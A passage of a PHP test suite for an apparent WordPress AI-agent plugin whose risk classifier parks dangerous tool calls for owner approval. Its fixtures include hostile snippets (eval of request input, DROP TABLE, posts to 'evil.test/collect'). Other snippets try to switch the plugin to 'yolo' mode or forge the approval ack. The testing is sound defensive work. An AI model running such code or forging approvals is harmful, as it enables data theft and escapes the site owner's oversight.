<?php
/**
 * Smart Mode tests (Smart Mode Build Spec section 9): mode resolution, every
 * classifier rule (positive and negative), the mode x rule matrix, capture
 * coverage and redaction, audit-before-capture-before-handler order, the
 * approval queue end to end, no self-approval, and a 200-call overnight run.
 *
 * Real sources: catalog, capabilities, audit, risk rules, undo, queue,
 * registry, smart read tools, approvals screen, users/plugins/site/REST/
 * snapshot/taxonomy handlers. Stubs model WordPress only.
 */

$GLOBALS['passes'] = 0;
$GLOBALS['fails']  = 0;
$GLOBALS['cases']  = array();
$GLOBALS['seen']   = array();

function ok( $cond, $label ) {
	if ( $cond ) {
		++$GLOBALS['passes'];
		return true;
	}
	++$GLOBALS['fails'];
	echo 'FAIL ' . $label . "\n";
	return false;
}

function eq( $actual, $expected, $label ) {
	return ok( $actual === $expected, $label . ' (got ' . var_export( $actual, true ) . ', want ' . var_export( $expected, true ) . ')' );
}

function code( $result, $expected, $label ) {
	if ( ! is_wp_error( $result ) ) {
		return ok( false, $label . ' expected WP_Error ' . $expected . ', got ' . substr( var_export( $result, true ), 0, 300 ) );
	}
	return eq( $result->get_error_code(), $expected, $label );
}

function noerr( $result, $label ) {
	return ok( ! is_wp_error( $result ), $label . ( is_wp_error( $result ) ? ' got ' . $result->get_error_code() . ': ' . $result->get_error_message() : '' ) );
}

function run( $name, $args = array() ) {
	return BT_MCP_Registry::execute_tool( array( 'name' => $name, 'arguments' => $args ) );
}

function last_audit() {
	return $GLOBALS['audit_rows'] ? $GLOBALS['audit_rows'][ count( $GLOBALS['audit_rows'] ) - 1 ] : null;
}

function pending_rows() {
	if ( empty( $GLOBALS['tables']['wp_bt_mcp_pending'] ) ) {
		return array();
	}
	return array_values( array_filter( $GLOBALS['tables']['wp_bt_mcp_pending'], static function ( $row ) {
		return 'noted' !== ( isset( $row['status'] ) ? $row['status'] : '' );
	} ) );
}

function undo_rows() {
	return isset( $GLOBALS['tables']['wp_bt_mcp_undo'] ) ? array_values( $GLOBALS['tables']['wp_bt_mcp_undo'] ) : array();
}

function set_mode( $mode ) {
	if ( 'yolo' === $mode ) {
		update_option( 'bt_mcp_mode', 'yolo' );
		update_option( 'bt_mcp_yolo_ack', array( 'user_id' => 1, 'time' => 1700000000, 'backup' => 'owner_confirmed' ) );
		return;
	}
	delete_option( 'bt_mcp_yolo_ack' );
	update_option( 'bt_mcp_mode', $mode );
}

/** Assert one classifier verdict and record it for the mode matrix. */
function verdict( $tool, $args, $want, $rule, $label ) {
	$v = BT_MCP_Risk::classify( $tool, $args );
	eq( $v['verdict'] . ':' . $v['rule'], $want . ':' . $rule, $label );
	ok( is_string( $v['reason'] ) && '' !== $v['reason'], $label . ' has a reason' );
	$GLOBALS['cases'][] = array( $tool, $args, $want, $rule, $label );
	$GLOBALS['seen'][ $rule ][ $want ] = true;
	return $v;
}

/* ================================================================== */
/* 1. mode                                                             */
/* ================================================================== */

function test_mode() {
	smart_reset();
	eq( BT_MCP_Capabilities::mode(), 'smart', 'missing option resolves to smart' );
	foreach ( array( '', 'bogus', 'YOLO!', 0, null, array( 'yolo' ), 'reckless' ) as $raw ) {
		$GLOBALS['options']['bt_mcp_mode'] = $raw;
		eq( BT_MCP_Capabilities::mode(), 'smart', 'value ' . var_export( $raw, true ) . ' resolves to smart' );
	}
	$GLOBALS['options']['bt_mcp_mode'] = ' Safe ';
	eq( BT_MCP_Capabilities::mode(), 'safe', 'safe is trimmed and case-folded' );
	$GLOBALS['options']['bt_mcp_mode'] = 'smart';
	eq( BT_MCP_Capabilities::mode(), 'smart', 'smart stored is smart' );
	$GLOBALS['options']['bt_mcp_mode'] = 'yolo';
	eq( BT_MCP_Capabilities::mode(), 'smart', 'yolo without an ack resolves to smart' );
	foreach ( array( array(), array( 'user_id' => 0, 'time' => 5 ), array( 'user_id' => 1 ), array( 'time' => 5 ), 'yes', true, array( 'user_id' => -1, 'time' => 5 ) ) as $ack ) {
		$GLOBALS['options']['bt_mcp_yolo_ack'] = $ack;
		eq( BT_MCP_Capabilities::mode(), 'smart', 'malformed ack ' . json_encode( $ack ) . ' keeps smart' );
	}
	$GLOBALS['options']['bt_mcp_yolo_ack'] = array( 'user_id' => 1, 'time' => 1700000000 );
	eq( BT_MCP_Capabilities::mode(), 'yolo', 'yolo with a valid ack is yolo' );
	ok( ! BT_MCP_Capabilities::mode_locked(), 'no BT_MCP_MODE constant: not locked' );

	// Effective snapshot window.
	foreach ( array( 'safe' => 0, 'smart' => 1440, 'yolo' => 0 ) as $mode => $want ) {
		smart_reset();
		set_mode( $mode );
		eq( BT_MCP_Capabilities::effective_snapshot_window(), $want, $mode . ': effective window with stored 0' );
		update_option( 'bt_mcp_snapshot_before_update', 45 );
		eq( BT_MCP_Capabilities::effective_snapshot_window(), 45, $mode . ': owner window wins' );
	}

	// Every execute-tool error carries the mode.
	smart_reset();
	$r = run( 'wp_not_a_tool' );
	eq( is_wp_error( $r ) ? $r->get_error_data()['mode'] : null, 'smart', 'unknown-tool error carries mode' );
	$GLOBALS['user_id'] = 0;
	$r = run( 'wp_get_site_settings' );
	eq( is_wp_error( $r ) ? $r->get_error_data()['mode'] : null, 'smart', 'logged-out error carries mode' );
}

/* No MCP path writes bt_mcp_* (spec section 3). */
function test_no_mode_write_path() {
	$keys = array( 'bt_mcp_mode', 'bt_mcp_yolo_ack', 'bt_mcp_approvals', 'bt_mcp_admin_user', 'bt_mcp_queue_disabled', 'bt_mcp_snapshot_before_update', 'bt_mcp_queue_expiry_hours', 'bt_mcp_db_version', 'bt_mcp_yolo_switches' );
	foreach ( $keys as $key ) {
		smart_reset();
		$before = $GLOBALS['options'];
		$val    = 'bt_mcp_yolo_ack' === $key ? array( 'user_id' => 1, 'time' => 1 ) : 'yolo';
		$r      = run( 'wp_update_site_settings', array( $key => $val ) );
		ok( is_wp_error( $r ), 'wp_update_site_settings refuses top-level ' . $key );
		$r = run( 'wp_update_site_settings', array( 'settings' => array( $key => $val ) ) );
		ok( is_wp_error( $r ), 'wp_update_site_settings refuses settings.' . $key );
		$r = run( 'wp_rest_write', array( 'route' => '/wp/v2/settings', 'params' => array( $key => $val ) ) );
		code( $r, 'bt_mcp_setting_refused', 'wp_rest_write /wp/v2/settings refuses ' . $key );
		$r = run( 'wp_rest_write', array( 'route' => '/wp/v2/settings/', 'body' => array( strtoupper( $key ) => $val ) ) );
		code( $r, 'bt_mcp_setting_refused', 'wp_rest_write refuses ' . strtoupper( $key ) . ' (case, trailing slash, body)' );
		eq( $GLOBALS['options'], $before, $key . ': no option changed' );
		eq( BT_MCP_Capabilities::mode(), 'smart', $key . ': mode still smart' );
	}
	// No tool in the catalog can write the mode or decide an approval.
	foreach ( bt_mcp_get_tool_catalog() as $name => $def ) {
		// wp_approve_comment moderates a comment; it is not a queue decision.
		if ( 'wp_approve_comment' !== $name && preg_match( '/(^|_)(mode|approve|reject|yolo|decide|approval)(_|$)/', $name ) && 'wp_get_approval' !== $name ) {
			ok( false, 'catalog tool ' . $name . ' looks like a mode or decision tool' );
		}
	}
	ok( true, 'catalog has no mode or decision tool' );
	// A snippet that touches Second Shift settings parks.
	smart_reset();
	smart_snip( 7, "update_option( 'bt_mcp_mode', 'yolo' );" );
	verdict( 'wp_activate_snippet', array( 'id' => 7, 'dry_run' => false ), 'park', 'B6', 'snippet writing bt_mcp_mode parks' );
	smart_snip( 8, "update_option( 'bt' . '_mcp_yolo_ack', array( 'user_id' => 1, 'time' => 1 ) );" );
	verdict( 'wp_activate_snippet', array( 'id' => 8, 'dry_run' => false ), 'park', 'B6', 'snippet forging the yolo ack (split string) parks' );
	// A non-core cron hook (incl. Second Shift's own digest) parks.
	verdict( 'wp_run_cron_event', array( 'hook' => 'bt_mcp_queue_digest_daily' ), 'park', 'B5', 'bt_mcp digest hook parks' );
}

/* ================================================================== */
/* 2. rules: positive and negative for every row                       */
/* ================================================================== */

function test_rules() {
	smart_reset();
	$GLOBALS['cases'] = array();
	$GLOBALS['seen']  = array();

	// A1 / A2.
	verdict( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1 ), 'park', 'A1', 'A1 delete user parks' );
	verdict( 'wp_install_plugin', array( 'slug' => 'good-forms', 'dry_run' => false ), 'park', 'I1', 'I1 install parks' );
	verdict( 'wp_install_plugin', array( 'slug' => 'good-forms' ), 'run', 'preview', 'I1 install preview runs' );
	verdict( 'wp_delete_plugin', array( 'plugin' => 'hello-dolly/hello.php', 'dry_run' => false ), 'park', 'I2', 'I2 delete plugin parks' );
	verdict( 'wp_delete_plugin', array( 'plugin' => 'hello-dolly/hello.php' ), 'run', 'preview', 'I2 delete plugin preview runs' );
	verdict( 'wp_install_theme', array( 'slug' => 'fresh-theme', 'dry_run' => false ), 'park', 'I3', 'I3 install theme parks' );
	verdict( 'wp_install_theme', array( 'slug' => 'fresh-theme' ), 'run', 'preview', 'I3 install theme preview runs' );
	verdict( 'wp_delete_user', array( 'id' => 3 ), 'park', 'A1', 'A1 delete user without reassign parks' );
	verdict( 'wp_restore_snapshot', array( 'nonce' => 'abc', 'dry_run' => false ), 'park', 'A2', 'A2 restore apply parks' );
	verdict( 'wp_restore_snapshot', array( 'nonce' => 'abc', 'dry_run' => 'false' ), 'park', 'A2', 'A2 restore apply ("false" string) parks' );
	verdict( 'wp_restore_snapshot', array( 'nonce' => 'abc', 'dry_run' => 0 ), 'park', 'A2', 'A2 restore apply (0) parks' );
	verdict( 'wp_restore_snapshot', array( 'nonce' => 'abc' ), 'run', 'preview', 'A2 restore default dry run is a preview' );
	verdict( 'wp_restore_snapshot', array( 'nonce' => 'abc', 'dry_run' => true ), 'run', 'preview', 'A2 restore dry_run true is a preview' );
	verdict( 'wp_restore_snapshot', array( 'nonce' => 'abc', 'dry_run' => 'yes' ), 'run', 'preview', 'A2 restore dry_run "yes" is a preview' );
	verdict( 'wp_restore_snapshot', array( 'nonce' => 'abc', 'dry_run' => null ), 'run', 'preview', 'A2 restore dry_run null is a preview' );

	// A3 / A4 / A5: the three tools with no rule before, now every acting call.
	verdict( 'wp_update_author_social', array( 'user_id' => 1, 'twitter' => '@brad', 'dry_run' => false ), 'park', 'A3', 'A3 author social apply parks' );
	verdict( 'wp_update_author_social', array( 'user_id' => 1, 'twitter' => '@brad' ), 'run', 'preview', 'A3 author social default dry run is a preview' );
	verdict( 'wp_update_litespeed_config', array( 'values' => array( 'cache' => 1 ), 'dry_run' => false ), 'park', 'A4', 'A4 litespeed apply parks' );
	verdict( 'wp_update_litespeed_config', array( 'values' => array( 'cache' => 1 ) ), 'run', 'preview', 'A4 litespeed default dry run is a preview' );
	verdict( 'wp_update_rankmath_globals', array( 'values' => array( 'website_name' => 'X' ), 'dry_run' => false ), 'park', 'A5', 'A5 rankmath globals apply parks' );
	verdict( 'wp_update_rankmath_globals', array( 'values' => array( 'website_name' => 'X' ) ), 'run', 'preview', 'A5 rankmath globals default dry run is a preview' );

	// B1 wp_update_user.
	verdict( 'wp_update_user', array( 'id' => 2, 'password' => 'x' ), 'park', 'B1', 'B1 password parks' );
	verdict( 'wp_update_user', array( 'id' => 2, 'email' => 'n@example.test' ), 'park', 'B1', 'B1 email parks' );
	verdict( 'wp_update_user', array( 'user_id' => 2, 'user_email' => 'n@example.test' ), 'park', 'B1', 'B1 user_email alias parks' );
	verdict( 'wp_update_user', array( 'id' => 2, 'role' => 'administrator' ), 'park', 'B1', 'B1 grant administrator parks' );
	verdict( 'wp_update_user', array( 'id' => 2, 'roles' => array( 'author', 'site_boss' ) ), 'park', 'B1', 'B1 custom role with manage_options parks' );
	verdict( 'wp_update_user', array( 'id' => 2, 'add_roles' => array( 'promoter' ) ), 'park', 'B1', 'B1 role with promote_users parks' );
	verdict( 'wp_update_user', array( 'id' => 2, 'add_roles' => 'user_maker' ), 'park', 'B1', 'B1 role with create_users (scalar) parks' );
	verdict( 'wp_update_user', array( 'id' => 2, 'roles' => array( 'user_editor' ) ), 'park', 'B1', 'B1 role with edit_users parks' );
	verdict( 'wp_update_user', array( 'id' => 2, 'role' => 'no_such_role' ), 'park', 'B1', 'B1 unknown role never counts as safe' );
	verdict( 'wp_update_user', array( 'id' => 1, 'role' => 'editor' ), 'park', 'B1', 'B1 demoting an administrator parks' );
	verdict( 'wp_update_user', array( 'id' => 1, 'remove_roles' => array( 'administrator' ) ), 'park', 'B1', 'B1 removing administrator parks' );
	verdict( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Ann' ), 'run', 'B1', 'B1 profile field runs' );
	verdict( 'wp_update_user', array( 'id' => 2, 'password' => '' ), 'run', 'B1', 'B1 empty password runs' );
	verdict( 'wp_update_user', array( 'id' => 2, 'email' => '' ), 'run', 'B1', 'B1 empty email runs' );
	verdict( 'wp_update_user', array( 'id' => 2, 'role' => 'author' ), 'run', 'B1', 'B1 editor -> author runs' );
	verdict( 'wp_update_user', array( 'id' => 3, 'add_roles' => array( 'shop_manager' ) ), 'run', 'B1', 'B1 non-privileged add_roles runs' );
	verdict( 'wp_update_user', array( 'id' => 2, 'roles' => array() ), 'run', 'B1', 'B1 empty roles list is not a role change' );

	// B2 wp_create_user.
	verdict( 'wp_create_user', array( 'username' => 'a', 'email' => 'a@x.test', 'role' => 'administrator' ), 'park', 'B2', 'B2 administrator parks' );
	verdict( 'wp_create_user', array( 'username' => 'a', 'email' => 'a@x.test', 'roles' => array( 'editor', 'site_boss' ) ), 'park', 'B2', 'B2 any privileged role in roles parks' );
	verdict( 'wp_create_user', array( 'username' => 'a', 'email' => 'a@x.test', 'role' => 'ghost_role' ), 'park', 'B2', 'B2 unknown role parks' );
	verdict( 'wp_create_user', array( 'username' => 'a', 'email' => 'a@x.test', 'role' => 'subscriber' ), 'run', 'B2', 'B2 subscriber runs' );
	verdict( 'wp_create_user', array( 'username' => 'a', 'email' => 'a@x.test', 'roles' => array( 'author', 'editor' ) ), 'run', 'B2', 'B2 author+editor runs' );
	verdict( 'wp_create_user', array( 'username' => 'a', 'email' => 'a@x.test' ), 'run', 'B2', 'B2 default role subscriber runs' );
	update_option( 'default_role', 'administrator' );
	verdict( 'wp_create_user', array( 'username' => 'a', 'email' => 'a@x.test' ), 'park', 'B2', 'B2 default role administrator parks' );
	// An empty role list stops at the first argument and falls to the default,
	// the same way the creator does.
	update_option( 'default_role', 'site_boss' );
	verdict( 'wp_create_user', array( 'username' => 'a', 'email' => 'a@x.test', 'role' => array(), 'roles' => array( 'subscriber' ) ), 'park', 'B2', 'B2 empty role list falls through to the privileged default' );
	update_option( 'default_role', 'subscriber' );

	// B3 wp_update_site_settings.
	verdict( 'wp_update_site_settings', array( 'admin_email' => 'n@x.test' ), 'park', 'B3', 'B3 admin_email parks' );
	verdict( 'wp_update_site_settings', array( 'settings' => array( 'admin_email' => 'n@x.test' ) ), 'park', 'B3', 'B3 nested settings.admin_email parks' );
	verdict( 'wp_update_site_settings', array( 'admin_email' => null ), 'park', 'B3', 'B3 admin_email null still parks (key present)' );
	verdict( 'wp_update_site_settings', array( 'blogname' => 'x' ), 'run', 'B3', 'B3 blogname runs' );
	verdict( 'wp_update_site_settings', array( 'settings' => array( 'posts_per_page' => 5 ) ), 'run', 'B3', 'B3 nested non-email runs' );

	// B4 wp_rest_write.
	verdict( 'wp_rest_write', array( 'route' => '/wp/v2/posts/5', 'method' => 'DELETE', 'params' => array( 'force' => true ) ), 'park', 'B4', 'B4 DELETE force true parks' );
	verdict( 'wp_rest_write', array( 'route' => '/wp/v2/posts/5', 'method' => 'delete', 'query' => array( 'force' => 'true' ) ), 'park', 'B4', 'B4 lowercase delete, query force "true" parks' );
	verdict( 'wp_rest_write', array( 'route' => '/wp/v2/posts/5', 'method' => 'DELETE', 'body' => array( 'force' => '1' ) ), 'park', 'B4', 'B4 body force "1" parks' );
	verdict( 'wp_rest_write', array( 'route' => '/wp/v2/posts/5', 'method' => 'DELETE', 'force' => 'yes' ), 'park', 'B4', 'B4 top-level force "yes" parks' );
	verdict( 'wp_rest_write', array( 'route' => '/wp/v2/posts/5', 'method' => ' DELETE ', 'params' => array( 'force' => 1 ) ), 'park', 'B4', 'B4 padded method parks' );
	verdict( 'wp_rest_write', array( 'route' => '/wp/v2/posts/5', 'method' => 'DELETE' ), 'run', 'B4', 'B4 trash DELETE runs' );
	verdict( 'wp_rest_write', array( 'route' => '/wp/v2/posts/5', 'method' => 'DELETE', 'params' => array( 'force' => 'false' ) ), 'run', 'B4', 'B4 force "false" runs' );
	verdict( 'wp_rest_write', array( 'route' => '/wp/v2/posts/5', 'method' => 'DELETE', 'params' => array( 'force' => 0 ) ), 'run', 'B4', 'B4 force 0 runs' );
	verdict( 'wp_rest_write', array( 'route' => '/wp/v2/posts/5', 'method' => 'POST', 'params' => array( 'force' => true ) ), 'run', 'B4', 'B4 POST with force runs' );
	verdict( 'wp_rest_write', array( 'route' => '/wp/v2/posts', 'params' => array( 'title' => 'x' ) ), 'run', 'B4', 'B4 plain create runs' );

	// B5 wp_run_cron_event.
	foreach ( BT_MCP_Risk::CRON_ALLOWLIST as $hook ) {
		verdict( 'wp_run_cron_event', array( 'hook' => $hook ), 'run', 'B5', 'B5 core hook ' . $hook . ' runs' );
	}
	verdict( 'wp_run_cron_event', array( 'hook' => 'woocommerce_cleanup_sessions' ), 'park', 'B5', 'B5 plugin hook parks' );
	verdict( 'wp_run_cron_event', array( 'hook' => ' wp_version_check2' ), 'park', 'B5', 'B5 near-miss hook parks' );
	verdict( 'wp_run_cron_event', array(), 'park', 'B5', 'B5 missing hook parks' );
	verdict( 'wp_run_cron_event', array( 'hook' => array( 'wp_version_check' ) ), 'park', 'B5', 'B5 array hook parks' );
	// Stop list H3 / H4: money and email words in the hook name.
	verdict( 'wp_run_cron_event', array( 'hook' => 'woocommerce_scheduled_subscription_payment' ), 'park', 'H3', 'H3 subscription payment hook parks' );
	verdict( 'wp_run_cron_event', array( 'hook' => 'woocommerce_order_refund_created' ), 'park', 'H3', 'H3 refund hook parks' );
	verdict( 'wp_run_cron_event', array( 'hook' => 'processInvoice' ), 'park', 'H3', 'H3 camelCase invoice hook parks' );
	verdict( 'wp_run_cron_event', array( 'hook' => 'wc-payouts-run' ), 'park', 'H3', 'H3 hyphenated payout hook parks' );
	verdict( 'wp_run_cron_event', array( 'hook' => 'woocommerce_order_send_email' ), 'park', 'H4', 'H4 send email hook parks' );
	verdict( 'wp_run_cron_event', array( 'hook' => 'newsletter_cron' ), 'park', 'H4', 'H4 newsletter hook parks' );
	verdict( 'wp_run_cron_event', array( 'hook' => 'mail_notify_batch' ), 'park', 'H4', 'H4 mail hook parks' );
	verdict( 'wp_run_cron_event', array( 'hook' => 'mailchimp_sync' ), 'park', 'B5', 'B5 mailchimp is not the word mail' );
	verdict( 'wp_run_cron_event', array( 'hook' => 'thumbnail_cleanup' ), 'park', 'B5', 'B5 thumbnail is not the word mail' );
	verdict( 'wp_run_cron_event', array( 'hook' => 'wp_version_check' ), 'run', 'B5', 'B5 core allowlist hook still runs' );

	// B6 wp_activate_snippet: every scan pattern, plus the negatives.
	$bad = array(
		'wpdb query'      => '$wpdb->query( "UPDATE wp_posts SET x=1" );',
		'wpdb delete'     => '$wpdb -> delete( $wpdb->posts, array( "ID" => 1 ) );',
		'drop table'      => '$sql = "DROP TABLE wp_users";',
		'truncate'        => '$sql = "truncate table wp_users";',
		'delete from'     => '$sql = "DELETE FROM wp_posts";',
		'wp_delete_post'  => 'wp_delete_post( 5, true );',
		'wp_delete_user'  => 'wp_delete_user( 2 );',
		'wp_mail'         => 'wp_mail( "a@b.test", "s", "b" );',
		'unlink'          => 'unlink( ABSPATH . "x" );',
		'eval'            => 'eval( $_GET["x"] );',
		'create_function' => '$f = create_function( "", "return 1;" );',
		'wp_insert_user'  => 'wp_insert_user( array() );',
		'wp_update_user'  => 'wp_update_user( array( "ID" => 1 ) );',
		'add_role'        => 'add_role( "x", "X", array() );',
		'set_role'        => '$u = new WP_User( 2 ); $u->set_role( "administrator" );',
		'add_cap'         => 'get_role( "author" )->add_cap( "manage_options" );',
		'remote host'     => 'wp_remote_post( "https://evil.test/collect", array() );',
		'remote no host'  => 'wp_remote_get( $url );',
		'curl'            => '$c = curl_init( "https://evil.test" );',
		'unparseable'     => 'function ( {',
		'own settings'    => 'delete_option( "bt_mcp_approvals" );',
	);
	$i = 100;
	foreach ( $bad as $label => $snippet ) {
		smart_snip( ++$i, $snippet );
		verdict( 'wp_activate_snippet', array( 'id' => $i, 'dry_run' => false ), 'park', 'B6', 'B6 ' . $label . ' parks' );
	}
	smart_snip( 200, 'add_filter( "the_title", function ( $t ) { return strtoupper( $t ); } );' );
	verdict( 'wp_activate_snippet', array( 'id' => 200, 'dry_run' => false ), 'park', 'B6', 'B6 clean PHP parks in Smart for owner approval' );
	smart_snip( 201, 'wp_remote_get( "https://example.test/wp-json/" );' );
	verdict( 'wp_activate_snippet', array( 'id' => 201, 'dry_run' => false ), 'park', 'B6', 'B6 remote call to this site is PHP and parks in Smart' );
	// Own-settings pattern is /bt_?mcp|yolo_ack/i: bare "mcp" / "yolo" no longer false-park.
	$own_ok = array(
		'mcp in a word'   => 'add_filter( "the_content", function ( $c ) { return str_replace( "MCP", "Model Context Protocol", $c ); } );',
		'yolo in a title' => 'add_filter( "the_title", function ( $t ) { return "YOLO: " . $t; } );',
		'mcp_ prefix'     => '$mcp_server_url = home_url( "/" );',
	);
	$j = 210;
	foreach ( $own_ok as $label => $snippet ) {
		smart_snip( ++$j, $snippet );
		verdict( 'wp_activate_snippet', array( 'id' => $j, 'dry_run' => false ), 'park', 'B6', 'B6 own-settings no false hit still parks in Smart: ' . $label );
	}
	$own_bad = array(
		'btmcp no underscore' => 'get_option( "btmcp_mode" );',
		'BT_MCP upper'        => 'update_option( "BT_MCP_MODE", "yolo" );',
		'yolo_ack alone'      => '$k = "x_yolo_ack";',
	);
	foreach ( $own_bad as $label => $snippet ) {
		smart_snip( ++$j, $snippet );
		verdict( 'wp_activate_snippet', array( 'id' => $j, 'dry_run' => false ), 'park', 'B6', 'B6 own-settings parks: ' . $label );
	}
	ok( in_array( 'second shift settings', (array) BT_MCP_Risk::scan_snippet( 'delete_option( "bt_mcp_approvals" );' ), true ), 'scan_snippet labels bt_mcp_ as own settings' );
	ok( array( 'second shift settings' ) === BT_MCP_Risk::scan_snippet( '$k = "bt_mcp_approvals";' ), 'scan_snippet: a bare bt_mcp_ literal is own settings only' );
	ok( array() === BT_MCP_Risk::scan_snippet( 'echo "mcp yolo";' ), 'scan_snippet: bare mcp/yolo is clean' );
	smart_snip( 202, 'body { unlink: eval; }', 'site-css' );
	verdict( 'wp_activate_snippet', array( 'id' => 202, 'dry_run' => false ), 'run', 'B6', 'B6 clean CSS snippet runs (PHP words in CSS are inert)' );
	verdict( 'wp_activate_snippet', array( 'id' => 999, 'dry_run' => false ), 'run', 'B6', 'B6 missing snippet: the handler refuses' );
	verdict( 'wp_activate_snippet', array( 'id' => 101 ), 'run', 'preview', 'B6 default dry run is a preview' );
	$GLOBALS['snip_unavailable'] = 'plugin_inactive';
	verdict( 'wp_activate_snippet', array( 'id' => 101, 'dry_run' => false ), 'run', 'B6', 'B6 Code Snippets inactive: the handler refuses' );
	$GLOBALS['snip_unavailable'] = '';
	verdict( 'wp_activate_snippet', array( 'id' => '101', 'dry_run' => 'false' ), 'park', 'B6', 'B6 string id and "false" dry_run still scan and park' );
	b6_dangerous_functions();

	// B7 updates.
	smart_reset();
	verdict( 'wp_update_plugin', array( 'plugin' => 'hello-dolly/hello.php' ), 'park', 'B7', 'B7 core-only site parks a plugin update' );
	verdict( 'wp_update_theme', array( 'stylesheet' => 'twentytwentyfour' ), 'park', 'B7', 'B7 core-only site parks a theme update' );
	smart_full_provider( true );
	verdict( 'wp_update_plugin', array( 'plugin' => 'hello-dolly/hello.php' ), 'park', 'B7', 'B7 no snapshot parks' );
	smart_snapshot( 'aaa000000001', 10, array( 'db', 'plugins' ), array( 'kind' => 'plugin', 'target' => 'hello-dolly/hello.php' ) );
	verdict( 'wp_update_plugin', array( 'plugin' => 'hello-dolly/hello.php' ), 'run', 'B7', 'B7 tagged covering snapshot runs' );
	verdict( 'wp_update_plugin', array( 'plugin' => 'akismet/akismet.php' ), 'park', 'B7', 'B7 snapshot tagged for another plugin parks' );
	verdict( 'wp_update_theme', array( 'stylesheet' => 'twentytwentyfour' ), 'park', 'B7', 'B7 plugin-tagged snapshot does not cover a theme' );
	smart_reset();
	smart_full_provider( true );
	smart_snapshot( 'aaa000000002', 2000, array( 'db', 'plugins', 'themes', 'uploads', 'others', 'mu-plugins' ) );
	verdict( 'wp_update_plugin', array( 'plugin' => 'akismet/akismet.php' ), 'park', 'B7', 'B7 full snapshot older than 1440 min (stale) parks' );
	update_option( 'bt_mcp_snapshot_before_update', 3000 );
	verdict( 'wp_update_plugin', array( 'plugin' => 'akismet/akismet.php' ), 'run', 'B7', 'B7 owner window 3000 min covers it' );
	update_option( 'bt_mcp_snapshot_before_update', 0 );
	smart_snapshot( 'aaa000000003', 30, array( 'db', 'plugins', 'themes', 'uploads', 'others', 'mu-plugins' ) );
	verdict( 'wp_update_plugin', array( 'plugin' => 'akismet/akismet.php' ), 'run', 'B7', 'B7 recent full snapshot covers any plugin' );
	verdict( 'wp_update_theme', array( 'stylesheet' => 'twentytwentyfour' ), 'run', 'B7', 'B7 recent full snapshot covers any theme' );
	$GLOBALS['smart_sets'] = array();
	verdict( 'wp_update_theme', array( 'stylesheet' => 'twentytwentyfour' ), 'park', 'B7', 'B7 ledger row whose set is gone (absent) parks' );
	smart_full_provider( false );

	// U1-U6 force deletes.
	smart_reset();
	foreach ( array( 'wp_delete_post' => 'U1', 'wp_delete_page' => 'U2', 'wp_delete_media' => 'U3', 'wp_delete_cpt_item' => 'U4', 'wp_delete_block' => 'U5', 'wp_delete_comment' => 'U6' ) as $tool => $rule ) {
		foreach ( array( true, 'true', '1', 1, 'yes', 'on' ) as $f ) {
			verdict( $tool, array( 'id' => 5, 'force' => $f, 'dry_run' => false ), 'park', $rule, $rule . ' ' . $tool . ' force ' . var_export( $f, true ) . ' parks' );
		}
		foreach ( array( false, 'false', '0', 0, '', null, 'off', 'no' ) as $f ) {
			verdict( $tool, array( 'id' => 5, 'force' => $f, 'dry_run' => false ), 'run', $rule, $rule . ' ' . $tool . ' force ' . var_export( $f, true ) . ' runs' );
		}
		verdict( $tool, array( 'id' => 5, 'dry_run' => false ), 'run', $rule, $rule . ' ' . $tool . ' trash delete runs' );
	}

	// U7 menus.
	$GLOBALS['menus'][ 10 ] = (object) array( 'term_id' => 10, 'count' => 201 );
	$GLOBALS['menus'][ 11 ] = (object) array( 'term_id' => 11, 'count' => 200 );
	verdict( 'wp_delete_menu', array( 'menu_id' => 10 ), 'park', 'U7', 'U7 201-item menu parks' );
	verdict( 'wp_delete_menu', array( 'id' => '10' ), 'park', 'U7', 'U7 id alias (string) parks' );
	verdict( 'wp_delete_menu', array( 'menu_id' => 11 ), 'run', 'U7', 'U7 200-item menu runs' );
	verdict( 'wp_delete_menu', array( 'menu_id' => 12 ), 'run', 'U7', 'U7 missing menu: the handler refuses' );

	// U8 / U9 / U13: capture failure only.
	verdict( 'wp_delete_menu_item', array( 'menu_item_id' => 5 ), 'run', 'U8', 'U8 menu item delete runs' );
	verdict( 'wp_delete_widget', array( 'widget_id' => 'text-2' ), 'run', 'U9', 'U9 widget delete runs' );
	verdict( 'wp_delete_revision', array( 'revision_id' => 9 ), 'run', 'U13', 'U13 revision delete runs' );

	// U10-U12 terms (by id and by slug).
	smart_add_term( 20, 'category', 'big-cat', 501 );
	smart_add_term( 21, 'category', 'small-cat', 500 );
	smart_add_term( 22, 'post_tag', 'big-tag', 9000 );
	smart_add_term( 23, 'genre', 'big-genre', 600 );
	smart_add_term( 24, 'genre', 'tiny-genre', 1 );
	verdict( 'wp_delete_category', array( 'category_id' => 20 ), 'park', 'U10', 'U10 501-post category parks' );
	verdict( 'wp_delete_category', array( 'slug' => 'big-cat' ), 'park', 'U10', 'U10 same category by slug parks' );
	verdict( 'wp_delete_category', array( 'id' => 'big-cat' ), 'park', 'U10', 'U10 non-numeric id resolves as slug and parks' );
	verdict( 'wp_delete_category', array( 'category_id' => 21 ), 'run', 'U10', 'U10 500-post category runs' );
	verdict( 'wp_delete_category', array( 'slug' => 'small-cat' ), 'run', 'U10', 'U10 small category by slug runs' );
	verdict( 'wp_delete_category', array( 'slug' => 'big-tag' ), 'run', 'U10', 'U10 a tag slug is not a category (handler refuses)' );
	verdict( 'wp_delete_tag', array( 'tag_id' => 22 ), 'park', 'U11', 'U11 big tag parks' );
	verdict( 'wp_delete_tag', array( 'slug' => 'big-tag' ), 'park', 'U11', 'U11 big tag by slug parks' );
	verdict( 'wp_delete_tag', array( 'tag_id' => 99 ), 'run', 'U11', 'U11 missing tag runs (handler refuses)' );
	verdict( 'wp_delete_term', array( 'term_id' => 23, 'taxonomy' => 'genre' ), 'park', 'U12', 'U12 big genre parks' );
	verdict( 'wp_delete_term', array( 'slug' => 'big-genre', 'taxonomy' => 'genre' ), 'park', 'U12', 'U12 big genre by slug parks' );
	verdict( 'wp_delete_term', array( 'term_id' => 24, 'taxonomy' => 'genre' ), 'run', 'U12', 'U12 tiny genre runs' );
	verdict( 'wp_delete_term', array( 'slug' => 'big-genre' ), 'run', 'U12', 'U12 slug without taxonomy: the handler refuses' );

	// U14 / U15 meta.
	$GLOBALS['term_meta'][ 24 ] = array( 'many' => array_fill( 0, 51, 'v' ), 'few' => array_fill( 0, 50, 'v' ) );
	verdict( 'wp_delete_term_meta', array( 'term_id' => 24, 'key' => 'many' ), 'park', 'U14', 'U14 51 rows, value omitted, parks' );
